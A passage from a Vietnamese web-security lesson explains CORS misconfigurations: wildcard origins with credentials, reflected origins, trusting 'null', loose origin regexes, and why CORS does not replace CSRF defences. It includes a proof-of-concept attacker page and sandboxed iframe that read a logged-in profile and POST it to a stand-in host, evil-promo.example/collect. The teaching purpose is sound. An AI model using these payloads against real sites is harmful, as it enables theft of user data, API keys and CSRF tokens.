<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Simple hay Preflight?</span><span class="lz-d">Request đơn giản (<code>GET</code>/<code>HEAD</code>/<code>POST</code> kèm header cơ bản và thân form/text) được gửi thẳng. Request phức tạp (<code>PUT</code>/<code>DELETE</code>, <code>application/json</code>, <code>Authorization</code>, <code>X-CSRF-Token</code>) kích hoạt trình duyệt tự gửi gói thăm dò <code>OPTIONS</code> (Preflight) trước — KHÔNG đính kèm cookie.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Server đóng dấu CORS</span><span class="lz-d">Backend đối chiếu <code>Origin</code> với danh sách trắng chặt chẽ; chỉ khi khớp mới trả <code>Access-Control-Allow-Origin</code> (cùng <code>Access-Control-Allow-Credentials: true</code> nếu cần gửi cookie/token) và <code>Vary: Origin</code>.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Trình duyệt thực thi SOP</span><span class="lz-d">Nếu header phản hồi đúng luật Fetch Standard cho trang đang gọi và chế độ <code>credentials</code>, trình duyệt trao nội dung cho JavaScript; nếu không, trình duyệt giấu body và ném lỗi mạng <code>TypeError</code>.</span></div>
</div>

<h3>Origin * kèm credentials, phản chiếu Origin tuỳ ý và Origin: null — thấy tận mắt trên LabFlow</h3>
<p>Giờ ta đi thẳng vào hai ý trọng tâm của đề cương bài này — <strong>Origin <code>*</code> với credentials</strong> và <strong>Phản chiếu Origin (Origin reflection)</strong> — vì ngoài đời thật lỗi thứ nhất chính là mồi lửa đẻ ra lỗi thứ hai.</p>
<p>Hãy hình dung cảnh quen thuộc: sinh viên gặp lỗi CORS khi gọi API cần đăng nhập (<code>GET /api/student/profile</code>) với <code>fetch(..., { credentials: 'include' })</code> (kèm cookie phiên). Phản xạ đầu tiên của nhiều người là đặt <code>Access-Control-Allow-Origin: *</code> (ký tự đại diện <em>wildcard</em> — cho phép mọi nơi) đi chung với <code>Access-Control-Allow-Credentials: true</code> (cho phép dùng thông tin xác thực). Rất may, chuẩn trình duyệt <strong>cấm tuyệt đối</strong> sự kết hợp này: Chrome lập tức chặn không cho JavaScript đọc phản hồi và in dòng cảnh báo đỏ nói rõ không được dùng dấu sao <code>*</code> khi chế độ <code>credentials</code> là <code>'include'</code>.</p>
<p>Vậy tại sao quy tắc tốt đó lại trở thành cái bẫy nguy hiểm? Bởi vì lập trình viên copy dòng lỗi đỏ đó lên mạng tìm lúc nửa đêm, gặp một đoạn mã "chữa cháy 2 dòng" rồi sửa backend thành: <strong>chép nguyên giá trị <code>req.headers.origin</code> mà client gửi lên dán vào <code>Access-Control-Allow-Origin</code></strong> kèm <code>Access-Control-Allow-Credentials: true</code> — hoặc bên Express gõ <code>cors({ origin: true, credentials: true })</code>! Lỗi đỏ trên Console biến mất ngay lập tức, bài demo đồ án chạy mượt, nhưng đồng thời backend vừa tự tay <strong>phá sập hoàn toàn tấm kính Same-Origin Policy</strong> trước cả thế giới internet!</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-5-2-cors-a1.webp" alt="Cơ chế lỗ hổng phản chiếu Origin tuỳ ý phá vỡ Same-Origin Policy: server bản lỗi chép nguyên Origin của trang độc vào Access-Control-Allow-Origin kèm Access-Control-Allow-Credentials, khiến trình duyệt mở khoá và trao dữ liệu riêng tư cho JavaScript của kẻ tấn công."></p>
<p>Quan sát hình minh hoạ trên để thấy trọn chuỗi sự cố. Bên trái, trang web độc gửi một request kèm cookie băng qua tấm kính bảo vệ màu xanh của trình duyệt tới kho ứng dụng bên phải. Thay vì tra danh sách trắng cố định, server bản lỗi lại dùng con dấu gương tự động: sao chép nguyên huy hiệu đỏ của kẻ lạ vào tờ giấy phép màu xanh kèm con dấu xác thực màu vàng rồi gắn lên tập hồ sơ mật. Trình duyệt thấy giấy phép khớp tên người hỏi lại có dấu xác thực, liền kéo tấm kính mở toang và trao thẳng tập hồ sơ riêng tư về tay JavaScript của kẻ tấn công.</p>

<p>Khoan đã — vậy nếu đặt <code>Access-Control-Allow-Origin: *</code> mà <strong>KHÔNG</strong> đặt <code>Access-Control-Allow-Credentials: true</code> thì sao? Với một API công khai thực sự, không cần đăng nhập và chỉ đọc (ví dụ danh mục phòng học công khai, dự báo thời tiết, phông chữ trên CDN công cộng), dấu sao <code>*</code> không kèm credentials là hoàn toàn bình thường và đúng mục đích. <strong>Nhưng cẩn thận một trường hợp "nếu… thì sao":</strong> nếu công ty có một trang quản trị mạng nội bộ (<em>intranet</em>, ví dụ <code>http://internal-hr.corp</code> chỉ vào được khi bật VPN công ty) không dùng cookie đăng nhập mà tin hoàn toàn vào địa chỉ IP nội bộ, rồi lại đặt <code>Access-Control-Allow-Origin: *</code> thì sao? Chỉ cần một nhân viên đang nối VPN mở nhầm một trang web lạ ngoài internet, trang lạ đó có thể lợi dụng trình duyệt của nhân viên làm cầu nối để gọi <code>fetch('http://internal-hr.corp/api/salaries')</code> mà chẳng cần cookie nào, rồi đọc sạch dữ liệu nội bộ!</p>

<p>Đây là đoạn mã trang web độc của kẻ tấn công đặt ở <code>evil-promo.example</code> — chỉ vỏn vẹn vài dòng JavaScript thông thường (đoạn mã HTML minh hoạ chạy trên trình duyệt, không chạy trực tiếp trong Node; cùng hành vi với Demo 1 ở dưới):</p>
<pre><code class="language-html"><span class="tok-comment">&lt;!-- Trang doc cua ke tan cong dat tai https://evil-promo.example (minh hoa PoC) --&gt;</span>
<span class="tok-comment">&lt;!-- Chi dinh kem duoc cookie khi cookie la SameSite=None; Secure hoac trinh duyet khong mac dinh Lax --&gt;</span>
&lt;script&gt;
  <span class="tok-comment">// 1. Khai thac phan chieu Origin tuy y (doc trom ho so + API key + CSRF token)</span>
  fetch(<span class="tok-string">'https://api.labflow.vn/v2-reflect/profile'</span>, { credentials: <span class="tok-string">'include'</span> })
    .then((r) =&gt; r.json())
    .then((secretData) =&gt; {
      <span class="tok-comment">// Gui du lieu danh cap ve may chu thu thap cua ke xau</span>
      fetch(<span class="tok-string">'https://evil-promo.example/collect'</span>, {
        method: <span class="tok-string">'POST'</span>,
        body: JSON.stringify(secretData),
      });
    });
&lt;/script&gt;

<span class="tok-comment">&lt;!-- 2. Khai thac Origin: null bang the iframe sandbox --&gt;</span>
&lt;iframe sandbox=<span class="tok-string">"allow-scripts allow-top-navigation allow-forms"</span>
        srcdoc=<span class="tok-string">"&lt;script&gt;fetch('https://api.labflow.vn/v3-null/profile',{credentials:'include'}).then(r=&gt;r.text()).then(d=&gt;fetch('https://evil-promo.example/collect',{method:'POST',body:d}));&lt;/script&gt;"</span>&gt;
&lt;/iframe&gt;</code></pre>

<div class="callout warn"><strong>Điều kiện cực quan trọng trên trình duyệt hiện đại (nối lại <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>):</strong> gọi <code>fetch(..., { credentials: 'include' })</code> từ <code>evil-promo.example</code> <strong>KHÔNG</strong> tự động gửi được cookie có cờ <code>SameSite=Lax</code> (là mặc định trên các trình duyệt Chromium hiện nay khi bỏ trống <code>SameSite</code>, và cũng là cấu hình chuẩn bạn đã đặt ở Bài 5.1) — vì trong yêu cầu con <code>fetch()</code> cross-site, trình duyệt giữ cookie ở nhà nên server trả <code>401</code>! Khai thác CORS kèm cookie chỉ đọc được dữ liệu đăng nhập khi thoả ít nhất một trong ba điều kiện thực tế sau: (1) cookie phiên được đặt là <code>SameSite=None; Secure</code> (rất hay gặp ở luồng SSO khác tên miền, widget nhúng hoặc hệ thống cũ), (2) kẻ xấu chạy JavaScript từ một nguồn gốc <strong>same-site</strong> — chẳng hạn một tên miền con anh em bị XSS (<code>https://blog.labflow.vn</code> gọi <code>https://api.labflow.vn</code> là khác Origin nhưng <em>cùng site</em> nên ngay cả <code>SameSite=Lax</code> vẫn gửi cookie!) hoặc trang HTTP bị MITM trên trình duyệt/cấu hình không bật kiểm tra same-site theo giao thức, hoặc (3) nạn nhân dùng trình duyệt cũ (hoặc Firefox/Safari khi server quên khai báo <code>SameSite</code>). <strong>Kết luận:</strong> <code>SameSite=Lax</code> làm hẹp bề mặt tấn công rất đáng kể, nhưng <em>tuyệt đối không thay thế được</em> danh sách trắng CORS chính xác!</div>

<p>Hãy để ý đoạn thứ hai: <code>&lt;iframe sandbox="allow-scripts ..."&gt;</code>. Khi trình duyệt dựng một khung <code>iframe</code> đặt chế độ hộp cát (<code>sandbox</code>) mà không có cờ <code>allow-same-origin</code>, chuẩn web gán cho khung đó một nguồn gốc mờ (<em>opaque origin</em>) gửi đi dưới dạng chuỗi chữ <code>Origin: null</code> (cũng bị tính là cross-site, nên cần cookie <code>SameSite=None; Secure</code> hoặc trình duyệt không mặc định <code>Lax</code> để gửi kèm cookie). Rất nhiều bạn sinh viên khi làm đồ án mở trực tiếp tệp <code>index.html</code> bằng đường dẫn <code>file://</code> nên thấy trình duyệt gửi <code>Origin: null</code>, bèn thêm chuỗi <code>'null'</code> vào danh sách trắng CORS rồi quên xoá khi đẩy lên server thật. Khi đó, bất kỳ trang độc nào trên mạng cũng tạo được <code>Origin: null</code> chỉ bằng một dòng <code>iframe sandbox</code>!</p>

<p>Giờ hãy chạy Demo 1 ngay trên máy bạn để đối chiếu tận mắt cả 5 ca: <code>Origin: *</code> kèm credentials, phản chiếu <code>Origin</code> tuỳ ý và tin cậy <code>Origin: null</code> khi cookie là <code>SameSite=None; Secure</code>, rồi xem chuyện gì xảy ra khi bật <code>SameSite=Lax</code> (chặn được <code>evil-promo.example</code> ở mã <code>401</code>, nhưng VẪN lộ sạch khi kẻ xấu đứng trên subdomain cùng site <code>blog.labflow.vn</code> bị XSS):</p>
<pre><code class="language-javascript"><span class="tok-comment">// Chay cuc bo: node chay/sec-5-2-cors/01-cors-loi-va-khai-thac.mjs</span>
<span class="tok-comment">// Trich doan chinh tu chay/sec-5-2-cors/01-cors-loi-va-khai-thac.mjs</span>
function simulateBrowserFetch({ pageOrigin, path, credentialsMode, cookieSameSite = <span class="tok-string">'None'</span> }) {
  const reqHeaders = { origin: pageOrigin };
  const sameSite = isSameSiteWithApi(pageOrigin);
  let cookieSent = false;

  if (credentialsMode === <span class="tok-string">'include'</span>) {
    <span class="tok-comment">// Trong fetch() subrequest: SameSite=Lax/Strict KHONG gui cookie khi cross-site!</span>
    <span class="tok-comment">// Cookie chi duoc gui neu la SameSite=None; Secure hoac nguon goi la same-site.</span>
    if (cookieSameSite === <span class="tok-string">'None'</span> || sameSite) {
      reqHeaders.cookie = &#96;sid=&#36;{VALID_SESSION}&#96;;
      cookieSent = true;
    }
  }
  const res = handleVulnerableApi({ path, headers: reqHeaders });
  <span class="tok-comment">// ... sau do trinh duyet kiem tra header ACAO / ACAC theo Fetch Standard ...</span>
}

function handleVulnerableApi({ path, headers }) {
  const origin = headers.origin;
  <span class="tok-comment">// ... kiem tra cookie phien dang nhap (thieu cookie -&gt; tra 401) ...</span>

  <span class="tok-comment">// LOI 1: Dat wildcard * cung luc voi credentials: true (trinh duyet chan JS doc)</span>
  if (path === <span class="tok-string">'/v1-wildcard/profile'</span>) {
    return {
      status: 200,
      headers: {
        <span class="tok-string">'content-type'</span>: <span class="tok-string">'application/json'</span>,
        <span class="tok-string">'access-control-allow-origin'</span>: <span class="tok-string">'*'</span>,
        <span class="tok-string">'access-control-allow-credentials'</span>: <span class="tok-string">'true'</span>,
      },
      body: STUDENT_PROFILE,
    };
  }

  <span class="tok-comment">// LOI 2: Phan chieu bat ky Origin nao client gui len + credentials: true</span>
  if (path === <span class="tok-string">'/v2-reflect/profile'</span>) {
    const resHeaders = { <span class="tok-string">'content-type'</span>: <span class="tok-string">'application/json'</span> };
    if (origin) {
      resHeaders[<span class="tok-string">'access-control-allow-origin'</span>] = origin;
      resHeaders[<span class="tok-string">'access-control-allow-credentials'</span>] = <span class="tok-string">'true'</span>;
    }
    return { status: 200, headers: resHeaders, body: STUDENT_PROFILE };
  }

  <span class="tok-comment">// LOI 3: Tin chuoi Origin: null (de quen sau khi test file:// cuc bo)</span>
  if (path === <span class="tok-string">'/v3-null/profile'</span>) {
    const allowed = [<span class="tok-string">'https://app.labflow.vn'</span>, <span class="tok-string">'null'</span>];
    const resHeaders = { <span class="tok-string">'content-type'</span>: <span class="tok-string">'application/json'</span> };
    if (origin &amp;&amp; allowed.includes(origin)) {
      resHeaders[<span class="tok-string">'access-control-allow-origin'</span>] = origin;
      resHeaders[<span class="tok-string">'access-control-allow-credentials'</span>] = <span class="tok-string">'true'</span>;
    }
    return { status: 200, headers: resHeaders, body: STUDENT_PROFILE };
  }
}</code></pre>
<div class="out">=== CA 1 — Origin: * kem credentials: true (cookie SameSite=None) ===
Request  Origin: https://evil-promo.example | Cookie SameSite=None | Gui cookie? CO
Response Status: 200
Response ACAO  : *
Response ACAC  : true
Quyet dinh SOP : Trinh duyet CHAN (TypeError): khong duoc dung wildcard "*" khi credentials: "include"
Du lieu bi doc : (khong doc duoc du lieu dang nhap)

=== CA 2 — Phan chieu Origin tuy y (cookie SameSite=None; Secure) ===
Request  Origin: https://evil-promo.example | Cookie SameSite=None | Gui cookie? CO
Response Status: 200
Response ACAO  : https://evil-promo.example
Response ACAC  : true
Quyet dinh SOP : TRINH DUYET MO CUA: JS trang doc DOC SACH response!
Du lieu bi doc : email=cuong.se@labflow.vn | apiKey=lf_live_9f8a7b6c5d4e3f2a | csrfToken=csrf_tok_778899aabbcc

=== CA 3 — Tin Origin: null tu iframe sandbox (cookie SameSite=None; Secure) ===
Request  Origin: null | Cookie SameSite=None | Gui cookie? CO
Response Status: 200
Response ACAO  : null
Response ACAC  : true
Quyet dinh SOP : TRINH DUYET MO CUA: JS trang doc DOC SACH response!
Du lieu bi doc : email=cuong.se@labflow.vn | apiKey=lf_live_9f8a7b6c5d4e3f2a | csrfToken=csrf_tok_778899aabbcc

=== CA 4a — Bat SameSite=Lax: evil-promo.example (cross-site) bi chan cookie ===
Request  Origin: https://evil-promo.example | Cookie SameSite=Lax | Gui cookie? KHONG
Response Status: 401
Response ACAO  : (khong co)
Response ACAC  : (khong co)
Quyet dinh SOP : SameSite=Lax KHONG gui cookie trong fetch() cross-site -&gt; server tra 401
Du lieu bi doc : (khong doc duoc du lieu dang nhap)

=== CA 4b — Bat SameSite=Lax: subdomain blog.labflow.vn bi XSS (same-site!) van lo ===
Request  Origin: https://blog.labflow.vn | Cookie SameSite=Lax | Gui cookie? CO
Response Status: 200
Response ACAO  : https://blog.labflow.vn
Response ACAC  : true
Quyet dinh SOP : TRINH DUYET MO CUA: JS trang doc DOC SACH response!
Du lieu bi doc : email=cuong.se@labflow.vn | apiKey=lf_live_9f8a7b6c5d4e3f2a | csrfToken=csrf_tok_778899aabbcc</div>

<p>Đọc kỹ các Ca 2, 3, 4a và 4b trong output thật ở trên: trước hết, Ca 4a cho thấy <code>SameSite=Lax</code> chặn được trang khác site (<code>evil-promo.example</code>) gửi cookie trong <code>fetch()</code> — server trả về <code>401</code> ngay. Nhưng Ca 2, 3 và 4b chứng minh bạn TUYỆT ĐỐI không thể ỷ lại vào <code>SameSite</code>: chỉ cần cookie là <code>SameSite=None; Secure</code> (hoặc trình duyệt cũ/không mặc định <code>Lax</code>), HOẶC kẻ xấu chạy được JS từ một subdomain cùng site như <code>blog.labflow.vn</code> bị XSS (Ca 4b), cookie VẪN được gửi đi và lỗi phản chiếu Origin giao sạch <code>apiKey=lf_live_9f8a7b6c5d4e3f2a</code> cùng <code>csrfToken=csrf_tok_778899aabbcc</code>! Một khi kẻ xấu đã đọc được token CSRF sống nhờ lỗi CORS, chúng lập tức gửi tiếp lệnh ghi có kèm đúng token CSRF đó — đánh sập luôn hàng rào Synchronizer Token bạn vừa xây ở <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>!</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Express <code>cors({ origin: true, credentials: true })</code> trông rất "an toàn", nhưng thực chất PHẢN CHIẾU MỌI ORIGIN trên đời!</strong> Rất nhiều lập trình viên tưởng nhầm <code>origin: true</code> nghĩa là "bật kiểm tra Origin chặt". Trong gói <code>cors</code> chính thức của Express, đặt <code>origin: true</code> là lệnh bảo middleware sao chép nguyên <code>req.header('Origin')</code> vào <code>Access-Control-Allow-Origin</code> cho mọi request! Ghép cùng <code>credentials: true</code>, đúng một chữ <code>true</code> đó tái hiện trọn vẹn Ca 2 chết người ở trên. Tuyệt đối không dùng <code>origin: true</code> trên production; luôn truyền danh sách trắng cụ thể hoặc hàm đối chiếu chính xác.</p></div>

<h3>Bốn kiểu kiểm tra Origin lỏng lẻo bị vượt — và vì sao CORS không thay thế được chống CSRF</h3>
<p>Sau khi biết không được phản chiếu bừa, nhiều người tự viết hàm kiểm tra chuỗi hoặc biểu thức chính quy (<em>regex</em>) cho <code>Origin</code> — và gần như mọi cách viết tay kiểu "nhanh gọn" đều để hở một đường luồn cực dễ vượt:</p>
<ul>
  <li><strong>Kiểm tra tiền tố (<code>origin.startsWith('https://labflow.vn')</code>):</strong> kẻ xấu đăng ký tên miền riêng rồi tạo subdomain <code>labflow.vn.evil.example</code> — bắt đầu bằng đúng <code>https://labflow.vn</code> nên lọt thẳng qua chốt!</li>
  <li><strong>Kiểm tra hậu tố (<code>origin.endsWith('labflow.vn')</code>):</strong> quên dấu chấm phân cách tên miền nên <code>https://evil-labflow.vn</code> hay <code>https://notlabflow.vn</code> vẫn khớp ngon lành.</li>
  <li><strong>Quên thoát dấu chấm trong regex (<code>/^https:&#92;/&#92;/.*&#92;.labflow.vn$/</code>):</strong> trong regex, dấu <code>.</code> trần khớp với <em>MỌI</em> ký tự, nên <code>https://x.labflowXvn</code> vẫn vượt qua — còn nếu thiếu neo đầu/cuối <code>^</code> và <code>$</code> thì càng toang nặng hơn.</li>
  <li><strong>Bỏ quên giao thức <code>https://</code> (<code>/&#92;.labflow&#92;.vn$/</code>):</strong> vô tình chấp nhận cả tên miền con chạy HTTP không mã hoá như <code>http://legacy.labflow.vn</code>. Ở Wi-Fi quán cà phê hoặc trường học, kẻ tấn công nghe lén/chèn gói (<em>MITM — Man-in-the-Middle</em>) có thể bơm JavaScript vào trang HTTP đó rồi gọi đọc dữ liệu từ API HTTPS có kèm cookie!</li>
</ul>

<p>Giờ hãy giải quyết triệt để hiểu lầm số 1 khi đi phỏng vấn: <strong>"API của em đã cấu hình CORS chặn hết tên miền lạ rồi, vậy có cần chống CSRF nữa không?"</strong> Câu trả lời ngắn gọn là <strong>CÓ — CORS KHÔNG THAY ĐƯỢC CHỐNG CSRF!</strong> Lý do nằm ngay ở cách chuẩn Fetch chia request khác nguồn thành hai nhóm: <strong>Simple Request (yêu cầu đơn giản)</strong> và <strong>Preflighted Request (yêu cầu cần thăm dò trước)</strong>:</p>
<ul>
  <li><strong>Simple request (KHÔNG gửi <code>OPTIONS</code> trước):</strong> phương thức là <code>GET</code>, <code>HEAD</code>, hoặc <code>POST</code>; chỉ chứa các header nằm trong danh sách an toàn mặc định của CORS; và nếu có <code>Content-Type</code> thì chỉ thuộc đúng 3 kiểu <code>application/x-www-form-urlencoded</code>, <code>multipart/form-data</code>, hoặc <code>text/plain</code>. Với nhóm này, trình duyệt <strong>gửi thẳng request tới server trước</strong>, server chạy xong lệnh đổi dữ liệu, rồi trình duyệt mới nhìn <code>Access-Control-Allow-Origin</code> <em>sau cùng</em> để quyết định có cho JavaScript đọc câu trả lời hay không!</li>
  <li><strong>Preflighted request (tự động gửi gói <code>OPTIONS</code> hỏi phép trước):</strong> bất kỳ phương thức nào ngoài <code>GET</code>/<code>HEAD</code>/<code>POST</code> (như <code>PUT</code>, <code>PATCH</code>, <code>DELETE</code>), HOẶC <code>Content-Type: application/json</code>, HOẶC có header tuỳ chỉnh (như <code>Authorization</code> hay <code>X-CSRF-Token</code>). Trình duyệt sẽ gửi gói thăm dò <code>OPTIONS</code> (không bao giờ đính kèm cookie!) mang theo <code>Access-Control-Request-Method</code> và <code>Access-Control-Request-Headers</code>. Nếu server từ chối gói <code>OPTIONS</code> này, trình duyệt dừng ngay lập tức và <strong>không bao giờ gửi request thật</strong>.</li>
</ul>

<table>
<thead>
<tr>
<th>Tiêu chí so sánh</th>
<th>CSRF (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>)</th>
<th>Cấu hình CORS sai (bài này)</th>
<th>XSS (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a>)</th>
</tr>
</thead>
<tbody>
<tr>
<td>Quyền chính kẻ xấu có được</td>
<td><strong>Ghi mù</strong> (ép đổi dữ liệu hộ nạn nhân, không đọc được response).</td>
<td><strong>Đọc khác nguồn</strong> dữ liệu API đã đăng nhập (và có thể đọc trộm token CSRF để nâng cấp thành ghi!).</td>
<td>Toàn quyền <strong>đọc + ghi</strong> như chính nạn nhân ngay bên trong trang của bạn.</td>
</tr>
<tr>
<td>JavaScript độc chạy ở đâu</td>
<td>Trên trang web riêng của kẻ xấu (<code>evil-promo.example</code>).</td>
<td>Trên trang của kẻ xấu (<code>evil-promo.example</code>) hoặc một subdomain tin cậy bị chiếm.</td>
<td>Bị chèn thẳng vào trong trang web tin cậy của bạn (<code>app.labflow.vn</code>).</td>
</tr>
<tr>
<td>CORS chặt có chặn được không?</td>
<td><strong>Không</strong> với <code>POST</code>/<code>GET</code> đơn giản (server đã đổi trạng thái trước khi trình duyệt xét <code>ACAO</code>).</td>
<td><strong>Có</strong> — danh sách trắng chính xác chặn hoàn toàn trang lạ đọc response.</td>
<td><strong>Không</strong> — mã độc đang chạy cùng nguồn gốc nên SOP/CORS thậm chí không kích hoạt!</td>
</tr>
<tr>
<td>Phòng thủ cốt lõi</td>
<td><code>SameSite=Lax</code> + kiểm Fetch Metadata (header <code>Sec-Fetch-Site</code> do trình duyệt tự gắn để báo request là <code>same-origin</code> / <code>same-site</code> / <code>cross-site</code>, xem <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>) / <code>Origin</code> + token CSRF.</td>
<td>Danh sách trắng <code>Origin</code> khớp chính xác (không phản chiếu, không <code>null</code>, không regex lỏng) + <code>Vary: Origin</code>.</td>
<td>Escape theo ngữ cảnh, làm sạch HTML và CSP chặt (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>).</td>
</tr>
<tr>
<td>Ảnh hưởng với Cookie vs <code>Authorization: Bearer</code></td>
<td>Tác động lên xác thực tự động (cookie); header <code>Bearer</code> thuần không tự đính kèm cross-site.</td>
<td>Nguy hiểm trực tiếp với API dùng <strong>cookie / xác thực tự động</strong> (và IP nội bộ); API chỉ dùng <code>Bearer</code> thì trang lạ không có token để gửi.</td>
<td>Đánh thủng <strong>cả hai</strong> — JS bị chèn đọc trực tiếp <code>Bearer</code> trong <code>localStorage</code>/bộ nhớ và gọi API như nạn nhân.</td>
</tr>
</tbody>
</table>

<p><strong>So sánh phiên Cookie với <code>Authorization: Bearer</code> (rất phổ biến ở đồ án SWP391):</strong> Vì sao phản chiếu <code>Origin</code> cực kỳ nguy hiểm với API xác thực bằng cookie, nhưng lại hầu như mất tác dụng đọc trộm dữ liệu trên API chỉ xác thực bằng <code>Authorization: Bearer &lt;jwt&gt;</code> lưu trong bộ nhớ JS hoặc <code>localStorage</code>? Vì trình duyệt tự động gắn cookie (hoặc HTTP Basic/NTLM/chứng chỉ client), còn token <code>Bearer</code> phải do chính JavaScript của trang web tự đọc ra rồi gắn vào header — mà SOP đã cô lập <code>localStorage</code> và bộ nhớ JS theo từng Origin nên <code>evil-promo.example</code> không có token nào để gửi và chỉ nhận <code>401</code>. Với API dùng <code>Bearer</code>, token thường chỉ bị lộ khi dính <strong>XSS</strong> ngay trong Origin của bạn chứ không phải lỗi CORS đơn lẻ — tuy nhiên vẫn phải giữ danh sách trắng CORS chính xác để phòng khi hệ thống dùng thêm cookie (như endpoint <code>/refresh</code> bằng HttpOnly cookie) hoặc dịch vụ nội bộ!</p>

<p>Chạy Demo 2 trên máy bạn để chứng kiến cả 4 hàm kiểm tra Origin lỏng bị vượt trong tích tắc, VÀ thấy tận mắt một lệnh <code>POST</code> đơn giản vẫn huỷ được lịch đặt phòng LabFlow ngay cả khi CORS từ chối nguồn gọi — đối lập với lệnh <code>DELETE</code> bị chặn đứng ngay từ bước <code>OPTIONS</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Chay cuc bo: node chay/sec-5-2-cors/02-regex-bypass-va-preflight.mjs</span>
<span class="tok-comment">// Trich doan chinh tu chay/sec-5-2-cors/02-regex-bypass-va-preflight.mjs</span>
const flawedValidators = [
  {
    name: <span class="tok-string">'startsWith("https://labflow.vn")'</span>,
    check: (o) =&gt; o.startsWith(<span class="tok-string">'https://labflow.vn'</span>),
    bypass: <span class="tok-string">'https://labflow.vn.evil.example'</span>,
  },
  {
    name: <span class="tok-string">'endsWith("labflow.vn")'</span>,
    check: (o) =&gt; o.endsWith(<span class="tok-string">'labflow.vn'</span>),
    bypass: <span class="tok-string">'https://evil-labflow.vn'</span>,
  },
  {
    name: <span class="tok-string">'regex /^https:&#92;/&#92;/.*&#92;.labflow.vn$/ (quen thoat dau cham)'</span>,
    check: (o) =&gt; /^https:&#92;/&#92;/.*&#92;.labflow.vn$/.test(o),
    bypass: <span class="tok-string">'https://x.labflowXvn'</span>,
  },
  {
    name: <span class="tok-string">'regex /&#92;.labflow&#92;.vn$/ (bo quen giao thuc https://)'</span>,
    check: (o) =&gt; /&#92;.labflow&#92;.vn$/.test(o),
    bypass: <span class="tok-string">'http://legacy.labflow.vn'</span>,
  },
];</code></pre>
<div class="out">--- PHAN 1: 4 KIEU KIEM TRA ORIGIN SAI BI VUOT ---
[BI VUOT] startsWith("https://labflow.vn")
  Origin gia : https://labflow.vn.evil.example
  Ly do      : Kiem tien to khong khoa dau cuoi -&gt; ten mien ke xau dung labflow.vn lam subdomain van khop
[BI VUOT] endsWith("labflow.vn")
  Origin gia : https://evil-labflow.vn
  Ly do      : Thieu dau cham phan cach -&gt; ten mien khac ket thuc bang labflow.vn van lot
[BI VUOT] regex /^https:&#92;/&#92;/.*&#92;.labflow.vn$/ (quen thoat dau cham)
  Origin gia : https://x.labflowXvn
  Ly do      : Dau "." khong thoat thanh "&#92;." khop MOI ky tu, ke ca "X"
[BI VUOT] regex /&#92;.labflow&#92;.vn$/ (bo quen giao thuc https://)
  Origin gia : http://legacy.labflow.vn
  Ly do      : Chap nhan HTTP khong ma hoa -&gt; ke tan cong MITM tren Wi-Fi bom JS goi API HTTPS

--- PHAN 2: SIMPLE REQUEST (KHONG PREFLIGHT) VS PREFLIGHT ---
Trang thai dat phong ban dau: CONFIRMED (Room B301)
Simple POST -&gt; HTTP 200 | ACAO=(khong co) | jsCanRead=false
Trinh duyet chan JS doc response, NHUNG trang thai phong tren server da doi thanh: CANCELLED_BY_SIMPLE_POST

Preflight OPTIONS cho DELETE -&gt; HTTP 403 | ACAO=(khong co)
Request DELETE that duoc gui? KHONG (trinh duyet dung ngay sau OPTIONS)
Trang thai phong tren server sau Preflight bi tu choi: CONFIRMED (Room B301)</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Console báo lỗi đỏ CORS nghĩa là server đã chặn được cuộc tấn công rồi!"</strong> Hãy nhìn lại dòng 18 của output thật bên trên: <code>ACAO=(khong co) | jsCanRead=false</code>, vậy mà <code>bookingStatus</code> trên server ĐÃ chuyển thành <code>CANCELLED_BY_SIMPLE_POST</code>! Với request đơn giản, lỗi CORS chỉ chặn không cho JavaScript của kẻ xấu <em>đọc tờ biên lai</em>, còn hành động huỷ phòng đã thực thi xong xuôi từ trước. Luôn ghép CORS chặt cùng các lớp chống CSRF (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>) cho mọi API đổi trạng thái có dùng cookie.</p></div>

<h3>Cấu hình CORS chuẩn production: danh sách trắng chính xác, Vary: Origin và kiểm soát Preflight</h3>
<p>Tin vui là: viết cấu hình CORS chuẩn production thực ra <em>dễ hơn và ngắn hơn</em> rất nhiều so với việc nghĩ ra những chuỗi regex phức tạp. Chỉ cần giữ vững 5 nguyên tắc sau:</p>
<ol>
  <li><strong>Dùng danh sách trắng dạng <code>Set</code> khớp chính xác từng ký tự, chuẩn hoá bằng <code>new URL()</code>:</strong> lưu từng nguồn gốc cụ thể (<code>https://app.labflow.vn</code>), từ chối <code>*</code>, <code>null</code>, dấu <code>/</code> thừa và các giao thức ngoài <code>http/https</code> ngay lúc khởi động server — để nếu biến môi trường cấu hình nhầm thì ứng dụng báo lỗi sớm thay vì âm thầm mở lỗ hổng.</li>
  <li><strong>Luôn trả header <code>Vary: Origin</code> khi phản hồi CORS thay đổi động theo người gọi:</strong> mỗi khi server quyết định giá trị <code>Access-Control-Allow-Origin</code> dựa trên <code>Origin</code> gửi lên, bạn BẮT BUỘC phải kèm <code>Vary: Origin</code> (và trên gói <code>OPTIONS</code> kèm <code>Vary: Origin, Access-Control-Request-Method, Access-Control-Request-Headers</code>). Vì sao? Nếu thiếu <code>Vary: Origin</code>, lớp bộ nhớ đệm trung gian (Cloudflare CDN, Nginx cache hoặc cache trình duyệt) có thể lưu bản phản hồi gắn <code>ACAO: https://app.labflow.vn</code> rồi trả nhầm bản đó cho <code>https://admin.labflow.vn</code> (làm hỏng web thật trên production) — hoặc trộn lẫn header giữa các nguồn gốc khác nhau (<em>cache poisoning — đầu độc bộ nhớ đệm</em>)!</li>
